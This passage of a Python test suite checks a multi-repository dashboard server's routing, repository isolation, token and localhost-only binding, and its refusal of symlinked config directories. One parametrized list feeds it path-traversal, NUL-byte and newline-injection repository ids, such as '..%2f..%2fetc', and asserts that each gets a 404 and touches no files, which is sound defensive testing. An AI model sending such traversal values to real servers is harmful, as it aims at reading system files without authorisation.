    code, _, raw = kdash.post("/api/backlog/file", {"op": "edit", "sha256": sha, "id": "r",
                                                    "fields": {"title": "Renamed"}})
    assert code == 200 and payload(raw)["notes"] == []
    sha = payload(raw)["sha256"]
    code, _, raw = kdash.post("/api/backlog/file", {"op": "edit", "sha256": sha, "id": "r",
                                                    "fields": {"status": "done"}})
    assert code == 200 and payload(raw)["notes"] == []  # closing an item is not a reopening
    sha = payload(raw)["sha256"]
    land_on_origin(flow, tmp_path, {"backlog.yml": (root / "backlog.yml").read_text(encoding="utf-8")})
    claims.create(flow.cfg, root, "r", run="20261125-0900-feature-r", lane="feature", phase=list(flow.cfg.phases)[-1],
                  status="waiting")
    code, _, raw = kdash.post("/api/backlog/file", {"op": "edit", "sha256": sha, "id": "r",
                                                    "fields": {"status": "ready"}})
    answer = payload(raw)
    assert code == 200 and answer["ok"] is True and len(answer["notes"]) == 1
    assert "released" in answer["notes"][0] and "Test" in answer["notes"][0]
    assert claims.read(flow.cfg, root, "r") is None
    assert "status: ready" in (root / "backlog.yml").read_text(encoding="utf-8")


# --------------------------------------------------------------------------- a map of repository contexts (W2)


def _live_context(repo: Path, cfg) -> repo_context.RepoContext:
    """`repo` as a live workspace context: `cfg`, and the runs directory it has now, frozen."""
    ctx = repo_context.single_context(repo.resolve(), cfg)
    return dataclasses.replace(ctx, repo=repo.resolve(), runs=repo_context.runs_dir(ctx))


def load_config_of(repo: Path):
    from agentflow.config import load_config

    return load_config(pack.pack_config(repo))


@dataclass
class Two:
    dash: Dash
    a: object  # the flow repository's context
    b: object  # the sparse repository's context, the default
    a_run: Run
    b_run: Run


def _serve(server) -> threading.Thread:
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return thread


class RecordedStarts:
    """Stands in for `spawn_run` over several repositories: records each call and creates the run in the repository
    it names, with that repository's current config."""

    def __init__(self, contexts: list) -> None:
        self.contexts = contexts
        self.calls: list[dict] = []

    def __call__(self, repo, lane, params, **kw):
        self.calls.append({"repo": Path(repo), "lane": lane, "params": dict(params), **kw})
        ctx = next(c for c in self.contexts if c.repo == Path(repo))
        return Run.create(ctx.cfg, Path(repo), lane, params).id


def _forbid_legacy(data: dict) -> None:
    data["guardrails"]["forbidden_paths"].append("legacy/**")


@pytest.fixture
def two(flow_repo, sparse_repo, monkeypatch):
    """A workspace server over the flow repository (A: the `python` pack, which also forbids `legacy/**`) and a sparse
    one (B), B preferred; each has one run, and A's waits on its plan approval. `dash.spawned` records each runner a
    resume starts (`Popen`), `dash.fake` each card start (`spawn_run`)."""
    spawned: list[dict] = []
    real_popen = subprocess.Popen

    def popen(command, *args, **kwargs):
        if isinstance(command, list) and "resume" in command:
            spawned.append({"command": command, **kwargs})
            return None
        return real_popen(command, *args, **kwargs)

    monkeypatch.setattr(subprocess, "Popen", popen)
    flow_repo.configure(edit=_forbid_legacy)
    b_cfg = load_config_of(sparse_repo)
    a, b = _live_context(flow_repo.root, flow_repo.cfg), _live_context(sparse_repo, b_cfg)
    a_run = awaiting(flow_repo, "alpha")
    b_run = Run.create(b_cfg, sparse_repo, "feature", {"module": "beta"})
    starts = RecordedStarts([a, b])
    server = dashboard.make_workspace_server([a, b], repo_context.engine_user_settings(), "127.0.0.1", 0, TOKEN,
                                             prefer=b.id, spawn_run=starts)
    thread = _serve(server)
    dash = Dash(server, server.server_address[1], flow_repo, spawned)
    dash.fake = starts
    yield Two(dash, a, b, a_run, b_run)
    server.close()
    thread.join(timeout=5)


@pytest.fixture
def empty_dash(flow_repo):
    server = dashboard.make_workspace_server([], repo_context.engine_user_settings(), "127.0.0.1", 0, TOKEN)
    thread = _serve(server)
    yield Dash(server, server.server_address[1], flow_repo)
    server.close()
    thread.join(timeout=5)


def test_a_workspace_server_over_two_repositories_answers_the_legacy_routes_for_the_default(two):
    assert two.dash.server.workspace is True and two.dash.server.default == two.b.id
    assert list(two.dash.server.repos) == [two.a.id, two.b.id]
    status, _, body = two.dash.get("/api/board")
    ids = [c["run_id"] for c in payload(body)["cards"]]
    assert status == 200 and two.b_run.id in ids and two.a_run.id not in ids
    assert two.dash.get(f"/api/runs/{two.a_run.id}")[0] == 404
    status, _, body = two.dash.get(f"/api/runs/{two.b_run.id}")
    assert status == 200 and payload(body)["run_id"] == two.b_run.id


def test_the_default_is_the_first_live_context_when_nothing_is_preferred(flow_repo, sparse_repo):
    bare = dataclasses.replace(_live_context(flow_repo.root, flow_repo.cfg), cfg=None, runs=None, state="not_set_up")
    live = _live_context(sparse_repo, load_config_of(sparse_repo))
    server = dashboard.make_workspace_server([bare, live], repo_context.engine_user_settings(), "127.0.0.1", 0, TOKEN)
    try:
        assert server.default == live.id and server.default_context() is server.repos[live.id]
        assert server.live_contexts() == [server.repos[live.id]]
    finally:
        server.server_close()


def test_with_no_default_a_legacy_route_is_404_and_info_still_answers(empty_dash):
    assert empty_dash.server.default is None and empty_dash.server.default_context() is None
    assert empty_dash.server.repo is None and empty_dash.server.cfg is None and empty_dash.server.config is None
    status, _, body = empty_dash.get("/api/board")
    assert status == 404 and payload(body)["error"] == "no repository"
    status, _, body = empty_dash.get("/api/info")
    assert status == 200 and payload(body) == {"name": "agentflow-harness", "version": pack.ENGINE_VERSION,
                                                "board_refresh_s": 2.0, "inbox_legacy": False, "done_shown": 10,
                                                "graph": {"enabled": False, "repos": False},
                                                "hosts": None,
                                                "integrations": {"github": True, "azure_devops": False, "github_enterprise": False,
                                                                 "gitlab": False, "gitlab_enterprise": False}}
    assert empty_dash.get("/api/workflow")[0] == 404
    assert empty_dash.post("/api/backlog", {"lane": "feature"})[0] == 404
    assert empty_dash.get("/api/board", token=None)[0] == 403  # the token is still checked first


def test_server_repo_cfg_and_config_follow_the_default_and_cfg_can_be_replaced(two, flow_repo):
    server, b = two.dash.server, two.dash.server.default_context()
    assert b.id == two.b.id
    assert server.repo == b.repo and server.cfg is b.cfg and server.config is b.config
    server.cfg = flow_repo.cfg
    assert server.default_context().cfg is flow_repo.cfg and server.cfg is flow_repo.cfg
    assert server.repos[two.a.id].cfg is flow_repo.cfg and server.repos[two.a.id] is not server.default_context()


def _is_self_server(node: ast.AST) -> bool:
    return (isinstance(node, ast.Attribute) and node.attr == "server" and isinstance(node.value, ast.Name)
            and node.value.id == "self")


def _server_misuses(tree: ast.AST) -> tuple[list[str], list[str]]:
    """Every use of `self.server` in `tree` that could reach the default repository, and the functions that call
    `self.server.default_context()`. A `self.server` is allowed only as the object of an attribute other than
    `repo`, `cfg` and `config`; any other place it appears in (an alias in any form, an argument of
    `getattr`/`setattr`/`delattr` or of anything else) is a misuse, so no syntax needs listing."""
    parents = {child: node for node in ast.walk(tree) for child in ast.iter_child_nodes(node)}
    misuses, calls = [], []
    for func in (n for n in ast.walk(tree) if isinstance(n, ast.FunctionDef)):
        for node in ast.walk(func):
            if (isinstance(node, ast.Call) and isinstance(node.func, ast.Name)
                    and node.func.id in ("getattr", "setattr", "delattr")
                    and node.args and _is_self_server(node.args[0])):
                misuses.append(f"{func.name}:{node.lineno}: {node.func.id}(self.server, ...)")
            if not _is_self_server(node):
                continue
            parent = parents.get(node)
            if not (isinstance(parent, ast.Attribute) and parent.value is node
                    and parent.attr not in ("repo", "cfg", "config")):
                misuses.append(f"{func.name}:{node.lineno}: {type(parent).__name__}")
            elif parent.attr == "default_context" and isinstance(parents.get(parent), ast.Call):
                calls.append(func.name)
    return misuses, calls


SERVER_MISUSES = {  # each form `_server_misuses` must catch
    "plain alias": "server = self.server\nserver.cfg",
    "tuple": "ctx, server = self._ctx, self.server\nserver.cfg",
    "annotated": "s: object = self.server\ns.repo",
    "walrus": "(s := self.server).cfg",
    "getattr": "getattr(self.server, 'cfg')",
    "setattr": "setattr(self.server, 'cfg', None)",
    "direct": "self.server.config",
    "argument": "use(self.server)",
}


def test_the_handler_never_reads_the_default_through_the_server():
    import inspect

    tree = ast.parse(inspect.getsource(dashboard))
    handler = next(n for n in tree.body if isinstance(n, ast.ClassDef) and n.name == "_Handler")
    misuses, calls = _server_misuses(handler)
    assert misuses == []
    assert set(calls) == {"_handle"}  # only the dispatcher picks the context
    assert all(isinstance(getattr(dashboard.DashboardServer, name), property) for name in ("repo", "cfg", "config"))
    # the walk catches what it is meant to catch, and only that
    for form, body in SERVER_MISUSES.items():
        sample = ast.parse("def f(self):\n" + "".join(f"    {line}\n" for line in body.splitlines()))
        assert _server_misuses(sample)[0], form
    fine = ast.parse("def f(self):\n    self.server.repos\n    self._ctx.cfg\n    self.server.token.encode()\n"
                     "    self.server.starts.append(1)\n    ctx = self.server.default_context(self._snap)\n")
    assert _server_misuses(fine) == ([], ["f"])


def test_info_numbers():
    assert dashboard.info_numbers({"board_refresh_s": 5, "done_shown": 20}) == (5.0, 20)
    assert isinstance(dashboard.info_numbers({"board_refresh_s": 5})[0], float)
    assert dashboard.info_numbers({}) == (2.0, 10)
    assert dashboard.info_numbers({"board_refresh_s": 0.1, "done_shown": 0}) == (2.0, 10)
    assert dashboard.info_numbers({"board_refresh_s": float("nan"), "done_shown": True}) == (2.0, 10)
    assert dashboard.info_numbers({"board_refresh_s": "x", "done_shown": 1001}) == (2.0, 10)
    assert dashboard.info_numbers({"board_refresh_s": 60, "done_shown": 1000}) == (60.0, 1000)


def test_port_of():
    assert dashboard.port_of({"port": 7788}) == 7788 and dashboard.port_of({"port": 0}) == 0
    assert dashboard.port_of({"port": 65535}) == 65535
    for block in ({}, {"port": -1}, {"port": 65536}, {"port": True}, {"port": "80"}, {"port": 1.5}, {"port": None}):
        with pytest.raises(ValueError, match="dashboard.port"):
            dashboard.port_of(block)


def test_info_for_a_server_with_no_default_uses_the_user_settings(flow_repo):
    for port in (7788, 99999):
        user = layers.UserSettings(layers.WorkspaceSettings((), (), ()),
                                   {"port": port, "board_refresh_s": 5, "done_shown": 20}, None)
        server = dashboard.make_workspace_server([], user, "127.0.0.1", 0, TOKEN)
        thread = _serve(server)
        try:
            status, _, body = Dash(server, server.server_address[1], flow_repo).get("/api/info")
            info = payload(body)
            assert status == 200 and server.default is None
            assert info["board_refresh_s"] == 5.0 and info["done_shown"] == 20 and info["inbox_legacy"] is False
        finally:
            server.close()
            thread.join(timeout=5)


def test_a_workspace_server_binds_127_0_0_1_with_a_long_token_only():
    user = repo_context.engine_user_settings()
    with pytest.raises(ValueError):
        dashboard.make_workspace_server([], user, "0.0.0.0", 0, TOKEN)
    with pytest.raises(ValueError):
        dashboard.make_workspace_server([], user, "127.0.0.1", 0, "x" * 10)


def test_a_default_whose_state_dir_changed_after_load_is_refused(two, sparse_repo, tmp_path):
    server = two.dash.server
    assert two.b in server.live_contexts()
    data = {**SPARSE_PACK, "paths": {"state_dir": str(tmp_path / "moved")}}
    (sparse_repo / ".agentflow" / "config.yaml").write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    status, _, body = two.dash.get("/api/board")
    assert status == 409 and "state directory changed" in payload(body)["error"]
    assert two.dash.get(f"/api/runs/{two.b_run.id}")[0] == 409
    assert two.dash.get("/api/info")[0] == 200
    assert server.default == two.b.id  # the default stays; it does not fall over to A
    assert server.live_contexts() == [server.repos[two.a.id]]


def test_the_default_is_sticky(two):
    a, b = two.a, two.b
    repos = {a.id: a, b.id: b}
    assert dashboard.choose_default(repos, a.id, None) == a.id
    assert dashboard.choose_default(repos, "elsewhere", None) == a.id
    unset_a = {a.id: dataclasses.replace(a, state="not_set_up", cfg=None), b.id: b}
    assert dashboard.choose_default(unset_a, a.id, None) == b.id
    for state in ("not_set_up", "error", "missing"):
        changed = {a.id: a, b.id: dataclasses.replace(b, state=state, cfg=None)}
        assert dashboard.choose_default(changed, a.id, b.id) == b.id
    assert dashboard.choose_default({a.id: a}, a.id, b.id) == b.id  # B left the map; it stays the default
    dead = {key: dataclasses.replace(ctx, state="error", cfg=None) for key, ctx in repos.items()}
    assert dashboard.choose_default(dead, a.id, None) is None
    assert dashboard.choose_default({}, None, None) is None

    server = two.dash.server
    server.snap = dataclasses.replace(server.snap, repos={a.id: a, b.id: dataclasses.replace(b, state="not_set_up")})
    status, _, body = two.dash.get("/api/board")
    assert status == 409 and payload(body)["error"].startswith(f"{b.name} is not live: ")
    server.snap = dataclasses.replace(server.snap, repos={a.id: a})
    status, _, body = two.dash.get("/api/board")
    assert status == 404 and payload(body)["error"] == "no repository"
    assert two.dash.get(f"/api/runs/{two.a_run.id}")[0] == 404  # never A's run on the legacy route
    assert server.default == b.id


def test_make_server_wraps_one_repository_exactly_as_before(dash):
    server = dash.server
    (ctx,) = server.repos.values()
    assert ctx.state == "live" and ctx.runs is None and ctx.cfg is dash.flow.cfg
    assert server.default == ctx.id and server.workspace is False and server.skipped == ()
    assert server.repo == dash.flow.root.resolve() and server.live_contexts() == [ctx]
    assert server.user_error is None and server.prefer is None


# --------------------------------------------------------------------------- /api/repos and the /api/repos/<id>/ prefix (W2)


def at(ctx, rest: str) -> str:
    """`rest` under `ctx`'s prefix."""
    return f"/api/repos/{ctx.id}/{rest}"


def _bytes(path: Path) -> bytes | None:
    return path.read_bytes() if path.exists() else None


def _b_pack(two, **extra) -> None:
    """Rewrite B's pack as `SPARSE_PACK` plus `extra` and serve it; its runs directory stays the same."""
    data = {**SPARSE_PACK, **extra}
    (two.b.repo / ".agentflow" / "config.yaml").write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    two.b.cfg = load_config_of(two.b.repo)


def test_api_repos_lists_every_repository_with_counts(two):
    server = two.dash.server
    status, _, raw = two.dash.get("/api/repos")
    data = payload(raw)
    assert status == 200
    rows = {row["id"]: row for row in data["repos"]}
    assert list(rows) == [two.a.id, two.b.id]
    assert [row["state"] for row in rows.values()] == ["live", "live"]
    assert rows[two.a.id]["waiting"] == 1 and rows[two.b.id]["waiting"] == 0
    assert data["default"] == server.default == two.b.id and data["skipped"] == []
    text = raw.decode("utf-8")
    assert "/" not in text and "\\" not in text  # no filesystem path anywhere
    assert two.dash.get("/api/repos", token=None)[0] == 403


def _freeze_clock(monkeypatch) -> None:
    """Stop the clock the views read, so two answers a moment apart agree on every age and duration."""
    from agentflow import views

    frozen = datetime.now(dashboard.UTC)

    class Frozen(datetime):
        @classmethod
        def now(cls, tz=None):
            return frozen if tz is not None else frozen.replace(tzinfo=None)

    monkeypatch.setattr(views, "datetime", Frozen)
    monkeypatch.setattr(dashboard, "datetime", Frozen)


MERGED_LISTS = {"inbox": ("items", "watch"), "agents": ("live", "exited")}  # the legacy routes that merge (W3)


def _get_scoped(two, route: str, monkeypatch) -> None:
    """Each repository's answer under its prefix, asked while the other is the default, is the one the legacy route
    gives while it is the default; the two answers differ; and a run of one repository is no run under the other."""
    server = two.dash.server
    _freeze_clock(monkeypatch)
    # what makes the two repositories' answers differ beyond their runs: a lesson of B's pack, a second run in A
    (two.b.repo / ".agentflow" / "lessons.md").write_text(
        "## L-0001 Run lint\n- source: 20261101-0800-feature-r0#3\n- target: gate_first_pass:lint\nRun it.\n",
        encoding="utf-8")
    Run.create(two.a.cfg, two.a.repo, "bug", {"task": "second"})
    answers = {}
    for this, other, run in ((two.a, two.b, two.a_run), (two.b, two.a, two.b_run)):
        rest = route.format(run=run.id)
        server.snap = dataclasses.replace(server.snap, default=this.id)  # the legacy route reads `this` now
        legacy = two.dash.get(f"/api/{rest}")
        server.snap = dataclasses.replace(server.snap, default=other.id)  # and the prefix must not follow it
        scoped = two.dash.get(at(this, rest))
        answers[this.id] = payload(scoped[2])
        if route in MERGED_LISTS:  # the legacy answer merges every repository, tagged: this one's are the prefix's
            merged = payload(legacy[2])
            assert scoped[0] == legacy[0] == 200, rest
            for key in MERGED_LISTS[route]:
                assert [r for r in merged[key] if r["repo"] == this.id] == answers[this.id][key], (rest, key)
                assert all(r["repo"] == this.id for r in answers[this.id][key]), (rest, key)
        else:
            assert scoped[0] < 500 and (scoped[0], answers[this.id]) == (legacy[0], payload(legacy[2])), rest
        if "{run}" in route:
            status, _, body = two.dash.get(at(other, rest))
            assert status == 404 and payload(body)["error"] == "no such run", rest
    if route in ("board", "workflow", "inbox", "lessons", "metrics"):
        assert answers[two.a.id] != answers[two.b.id]


def _backlog_log(ctx) -> bytes | None:
    return _bytes(ctx.runs / "backlog.jsonl")


def _b_cards(two) -> None:
    """Let B's Backlog take a bug card, as A's (the `python` pack) does."""
    _b_pack(two, dashboard={"backlog": {"new_task": {"bug": ["issue", "task", "after"]}}})


def _add_card(two, ctx, task: str) -> str:
    status, _, body = two.dash.post(at(ctx, "backlog"), {"lane": "bug", "fields": {"task": task}})
    assert status == 200, body
    return payload(body)["key"]


def _post_backlog(two) -> None:
    _b_cards(two)
    for this, other in ((two.a, two.b), (two.b, two.a)):
        before = _backlog_log(other)
        _add_card(two, this, f"Traceback in {this.name}")
        assert f"Traceback in {this.name}" in _backlog_log(this).decode("utf-8")
        assert _backlog_log(other) == before


def _post_backlog_remove(two) -> None:
    _b_cards(two)
    for this, other in ((two.a, two.b), (two.b, two.a)):
        key = _add_card(two, this, f"Traceback in {this.name}")
        mine, theirs = _backlog_log(this), _backlog_log(other)
        assert two.dash.post(at(other, "backlog/remove"), {"item": key})[0] in (400, 404, 409)
        assert (_backlog_log(this), _backlog_log(other)) == (mine, theirs)
        assert two.dash.post(at(this, "backlog/remove"), {"item": key})[0] == 200
        assert _backlog_log(this) != mine and _backlog_log(other) == theirs


def _post_backlog_start(two) -> None:
    _b_cards(two)
    for this, other in ((two.a, two.b), (two.b, two.a)):
        key = _add_card(two, this, f"Traceback in {this.name}")
        calls = len(two.dash.fake.calls)
        assert two.dash.post(at(other, "backlog/start"), {"item": key})[0] in (400, 404, 409)
        settle(two.dash)
        assert len(two.dash.fake.calls) == calls
        assert two.dash.post(at(this, "backlog/start"), {"item": key})[0] == 202
        settle(two.dash)
        assert [c["repo"] for c in two.dash.fake.calls[calls:]] == [this.repo]


def _post_backlog_file(two) -> None:
    text = "version: 1\nitems:\n  - id: r\n    title: Ready one\n    status: ready\n"
    for ctx in (two.a, two.b):  # only B's pack reads its backlog.yml; A's is a capability-map pack
        (ctx.repo / "backlog.yml").write_text(text, encoding="utf-8")
    _b_pack(two, work_source={"kind": "backlog"})
    a_file, b_file = two.a.repo / "backlog.yml", two.b.repo / "backlog.yml"
    edit = {"op": "edit", "id": "r", "fields": {"title": "Renamed"}, "sha256": hashlib.sha256(text.encode()).hexdigest()}
    status, _, body = two.dash.post(at(two.a, "backlog/file"), edit)
    assert status in (400, 409) and payload(body)["error"]
    assert a_file.read_text(encoding="utf-8") == text and b_file.read_text(encoding="utf-8") == text
    status, _, body = two.dash.post(at(two.b, "backlog/file"), edit)
    assert status == 200, body
    assert "Renamed" in b_file.read_text(encoding="utf-8") and a_file.read_text(encoding="utf-8") == text


def _config_text(two, ctx) -> dict:
    status, _, body = two.dash.get(at(ctx, "config"))
    assert status == 200
    return payload(body)


def _post_config_preview(two) -> None:
    for this, other in ((two.a, two.b), (two.b, two.a)):
        files = {c.id: Path(c.cfg.path).read_bytes() for c in (this, other)}
        data = _config_text(two, this)
        assert ("legacy/**" in data["text"]) == (this is two.a)
        change = {"base_sha256": data["sha256"], "text": data["text"] + "# previewed\n"}
        status, _, body = two.dash.post(at(this, "config/preview"), change)
        assert status == 200 and "+# previewed" in payload(body)["diff"]
        status, _, body = two.dash.post(at(other, "config/preview"), change)  # not the other's file's hash
        assert status == 409
        assert {c.id: Path(c.cfg.path).read_bytes() for c in (this, other)} == files


def _post_config_save(two) -> None:
    for this, other in ((two.a, two.b), (two.b, two.a)):
        theirs = Path(other.cfg.path).read_bytes()
        data = _config_text(two, this)
        change = {"base_sha256": data["sha256"], "text": data["text"] + f"# saved in {this.name}\n"}
        status, _, body = two.dash.post(at(this, "config/save"), change)
        assert status == 200 and payload(body)["saved"] is True
        assert f"# saved in {this.name}" in Path(this.cfg.path).read_text(encoding="utf-8")
        assert Path(other.cfg.path).read_bytes() == theirs


def _post_run_action(two) -> None:
    for this, other, run, other_run in ((two.a, two.b, two.a_run, two.b_run), (two.b, two.a, two.b_run, two.a_run)):
        mine, theirs = _bytes(run.dir / "events.jsonl"), _bytes(other_run.dir / "events.jsonl")
        status, _, body = two.dash.post(at(other, f"runs/{run.id}/pause"))
        assert status == 404 and _bytes(run.dir / "events.jsonl") == mine
        assert two.dash.post(at(this, f"runs/{run.id}/pause"))[0] == 200
        assert [e["by"] for e in two.dash.flow.events(Run.load(this.repo, run.id), "run_paused")] == ["dashboard"]
        assert _bytes(other_run.dir / "events.jsonl") == theirs


REPO_GETS = ["board", "workflow", "agents", "inbox", "lessons", "metrics", "scorecard", "runs/{run}",
             *(f"runs/{{run}}/{what}" for what in ("artifacts", "plan", "files", "changes", "sessions", "events",
                                                   "findings"))]
REPO_POSTS = {"backlog": _post_backlog, "backlog/file": _post_backlog_file, "backlog/start": _post_backlog_start,
              "backlog/remove": _post_backlog_remove, "config/preview": _post_config_preview,
              "config/save": _post_config_save, "runs/<id>/<action>": _post_run_action}


@pytest.mark.parametrize("method, route", [*(("GET", r) for r in REPO_GETS), *(("POST", r) for r in REPO_POSTS)])
def test_every_repository_route_is_scoped_to_its_context(two, monkeypatch, method, route):
    if method == "GET":
        _get_scoped(two, route, monkeypatch)
    else:
        REPO_POSTS[route](two)


def test_the_same_run_id_in_two_repositories_is_each_repositorys_own(two):
    run_id = "20261126-1200-same"
    a_run = Run.create(two.a.cfg, two.a.repo, "feature", {"module": "same"}, run_id=run_id)
    b_run = Run.create(two.b.cfg, two.b.repo, "bug", {"task": "same"}, run_id=run_id)
    assert payload(two.dash.get(at(two.a, f"runs/{run_id}"))[2])["lane"] == "feature"
    assert payload(two.dash.get(at(two.b, f"runs/{run_id}"))[2])["lane"] == "bug"
    a_run.emit("hitl_raised", kind="blocked", key="build/impl", summary="stuck")
    questions = [hitl.Question("q1", "Which one?", [hitl.Option("A", "this one", True)], [], "spec_gap")]
    hitl.raise_hitl(two.b.cfg, b_run, "needs_human", "define/draft", "Decide", questions)

    theirs = _bytes(b_run.dir / "events.jsonl")
    status, _, body = two.dash.post(at(two.a, f"runs/{run_id}/approve"))
    assert status == 200 and payload(body)["resumed"] is True
    assert _bytes(b_run.dir / "events.jsonl") == theirs and b_run.refresh()["waiting"] is not None
    assert [s["cwd"] for s in two.dash.spawned] == [two.a.repo]

    mine = _bytes(a_run.dir / "events.jsonl")
    status, _, body = two.dash.post(at(two.b, f"runs/{run_id}/answer"), {"answers": {"q1": "A"}})
    assert status == 200 and payload(body)["complete"] is True
    assert _bytes(a_run.dir / "events.jsonl") == mine and b_run.refresh()["waiting"] is None

    theirs = _bytes(b_run.dir / "events.jsonl")
    assert two.dash.post(at(two.a, f"runs/{run_id}/cancel"))[0] == 200
    assert a_run.refresh()["status"] == "cancelled" and b_run.refresh()["status"] != "cancelled"
    assert _bytes(b_run.dir / "events.jsonl") == theirs


def test_json_bytes_survives_a_lone_surrogate():
    out = dashboard._json_bytes({"name": "a\udcffb"})
    assert isinstance(out, bytes) and out.startswith(b'{"name": "a') and out.endswith(b'b"}')
    assert dashboard._json_bytes({"x": "é<&>"}) == '{"x": "é\\u003c\\u0026\\u003e"}'.encode("utf-8")


def test_a_repository_whose_state_dir_changed_after_load_is_refused_under_its_prefix(two, tmp_path):
    _b_pack(two, paths={"state_dir": str(tmp_path / "moved")})
    for rest in ("board", "workflow", "inbox", "config", f"runs/{two.b_run.id}", f"runs/{two.b_run.id}/plan"):
        status, _, body = two.dash.get(at(two.b, rest))
        assert status == 409 and "state directory changed" in payload(body)["error"], rest
    status, _, body = two.dash.post(at(two.b, "backlog"), {"lane": "bug", "fields": {"task": "t"}})
    assert status == 409 and "state directory changed" in payload(body)["error"]
    assert two.dash.get(at(two.a, "board"))[0] == 200 and two.dash.get("/api/info")[0] == 200
    assert two.b.id in [row["id"] for row in payload(two.dash.get("/api/repos")[2])["repos"]]


def test_a_settings_save_lands_on_the_current_context(two, monkeypatch):
    server, real_save = two.dash.server, config_edit.save

    def save(path, proposal):  # a rescan replaces B's context while the save is being written
        digest = real_save(path, proposal)
        snap = server.snap
        server.snap = dataclasses.replace(snap, repos={**snap.repos, two.b.id: dataclasses.replace(snap.repos[two.b.id])})
        return digest

    monkeypatch.setattr(config_edit, "save", save)
    data = _config_text(two, two.b)
    status, _, body = two.dash.post(at(two.b, "config/save"), {"base_sha256": data["sha256"],
                                                               "text": data["text"] + "dashboard:\n  show_done_days: 3\n"})
    assert status == 200 and payload(body)["saved"] is True
    current = server.snap.repos[two.b.id]
    assert current is not two.b and current.cfg.dashboard["show_done_days"] == 3


def test_a_symlinked_agentflow_directory_cannot_be_saved_through(two, tmp_path):
    from agentflow.repo_set import RepoRef

    root = tmp_path / "linked"
    root.mkdir()
    run_git(root, "init", "-q", "-b", "main")
    elsewhere = tmp_path / "elsewhere" / ".agentflow"
    elsewhere.mkdir(parents=True)
    target = elsewhere / "config.yaml"
    target.write_text(yaml.safe_dump(SPARSE_PACK, sort_keys=False), encoding="utf-8")
    (root / ".agentflow").symlink_to(elsewhere, target_is_directory=True)
    root = root.resolve()
    ctx = repo_context.load_context(RepoRef(pack.repo_id(root), "linked", root, "live"))
    assert ctx.state == "error"
    server = two.dash.server
    server.snap = dataclasses.replace(server.snap, repos={**server.snap.repos, ctx.id: ctx})
    before, listing = target.read_bytes(), sorted(p.name for p in elsewhere.iterdir())
    text = before.decode("utf-8")
    status, _, body = two.dash.post(at(ctx, "config/save"), {"base_sha256": config_edit.sha256(text),
                                                             "text": text + "# through the link\n"})
    assert status == 409 and "symlink" in payload(body)["error"]
    assert target.read_bytes() == before and sorted(p.name for p in elsewhere.iterdir()) == listing
    assert two.dash.get(at(ctx, "config"))[0] == 409


def test_a_prefixed_route_serves_that_repository(two):
    a_ids = [c["run_id"] for c in payload(two.dash.get(at(two.a, "board"))[2])["cards"]]
    b_ids = [c["run_id"] for c in payload(two.dash.get(at(two.b, "board"))[2])["cards"]]
    assert a_ids == [two.a_run.id] and b_ids == [two.b_run.id]
    assert two.dash.get(at(two.b, "info"))[0] == 200
    a_flow = payload(two.dash.get(at(two.a, "workflow"))[2])
    assert a_flow == json.loads(dashboard._json_bytes(workflow_view(two.a.cfg)))
    assert a_flow != payload(two.dash.get(at(two.b, "workflow"))[2])


def test_a_run_id_of_one_repository_under_another_is_404(two):
    waiting = Run.load(two.a.repo, two.a_run.id).state["waiting"]
    assert waiting is not None
    for rest in (f"runs/{two.a_run.id}", f"runs/{two.a_run.id}/plan"):
        assert two.dash.get(at(two.b, rest))[0] == 404
    assert two.dash.post(at(two.b, f"runs/{two.a_run.id}/approve"))[0] == 404
    assert Run.load(two.a.repo, two.a_run.id).state["waiting"] == waiting


def test_an_action_changes_only_the_repository_it_names(two):
    logs = {path: path.read_bytes() for path in two.b.runs.glob("*/events.jsonl")}
    assert logs
    assert two.dash.post(at(two.a, f"runs/{two.a_run.id}/approve"))[0] == 200  # a phase approval: it rests
    stuck = Run.create(two.a.cfg, two.a.repo, "feature", {"module": "stuck"})
    stuck.emit("hitl_raised", kind="blocked", key="build/impl", summary="stuck")
    status, _, body = two.dash.post(at(two.a, f"runs/{stuck.id}/approve"))
    assert status == 200 and payload(body)["resumed"] is True
    (spawn,) = two.dash.spawned
    assert spawn["cwd"] == two.a.repo and spawn["command"][-2:] == ["resume", stuck.id]
    assert {path: path.read_bytes() for path in two.b.runs.glob("*/events.jsonl")} == logs


def _record_file_access(monkeypatch) -> list[str]:
    """Wrap the calls every `Path` method and `glob` reach the filesystem through, recording the first argument of
    each one a request-handler thread makes."""
    import builtins
    import io

    seen: list[str] = []

    def wrap(real):
        def wrapper(*args, **kwargs):
            if "process_request_thread" in threading.current_thread().name:
                try:
                    seen.append(os.fspath(args[0]) if args else ".")
                except TypeError:
                    seen.append(repr(args[0]))
            return real(*args, **kwargs)
        return wrapper

    for module, name in ((os, "stat"), (os, "lstat"), (os, "scandir"), (os, "listdir"), (io, "open"),
                         (builtins, "open")):
        monkeypatch.setattr(module, name, wrap(getattr(module, name)))
    return seen


UNKNOWN_IDS = ["..%2f..%2fetc", "%00", "a%0ab", "%2e%2e", "", "{A_UPPER}", "x" * 5000, "{A}%2F..%2F{B}", "%7Eroot"]


@pytest.mark.parametrize("raw", UNKNOWN_IDS, ids=["dots", "nul", "newline", "dotdot", "empty", "upper", "long",
                                                  "slash", "tilde"])
def test_an_id_the_map_does_not_hold_is_404_and_reads_nothing(two, monkeypatch, raw):
    raw = raw.replace("{A_UPPER}", two.a.id.upper()).replace("{A}", two.a.id).replace("{B}", two.b.id)
    seen = _record_file_access(monkeypatch)
    assert two.dash.get(at(two.a, "board"))[0] == 200 and seen  # the wrappers see what a known id reads
    for method, rest in (("GET", "board"), ("GET", f"runs/{two.a_run.id}"), ("GET", "info"),
                         ("POST", f"runs/{two.a_run.id}/approve"), ("POST", "backlog")):
        seen.clear()
        status, _, body = two.dash.request(method, f"/api/repos/{raw}/{rest}", body={} if method == "POST" else None)
        assert status == 404 and payload(body)["error"], rest
        assert seen == [], rest


def test_a_repository_that_cannot_serve_answers_409_with_the_reason(two, tmp_path):
    server = two.dash.server
    bare = repo_context.RepoContext("bare-00000001", "bare", tmp_path / "bare", state="not_set_up")
    broken = repo_context.RepoContext("broken-00000002", "broken", tmp_path / "broken", state="error",
                                      error="the pack broke on line 3")
    gone = dataclasses.replace(two.b, state="missing")
    server.snap = dataclasses.replace(server.snap, repos={c.id: c for c in (two.a, bare, broken, gone)})
    for ctx, words in ((bare, "not set up"), (broken, "the pack broke on line 3"), (gone, "left the workspace")):
        status, _, body = two.dash.get(at(ctx, "board"))
        assert status == 409 and words in payload(body)["error"]
        assert two.dash.post(at(ctx, "backlog"), {"lane": "bug", "fields": {"task": "t"}})[0] == 409
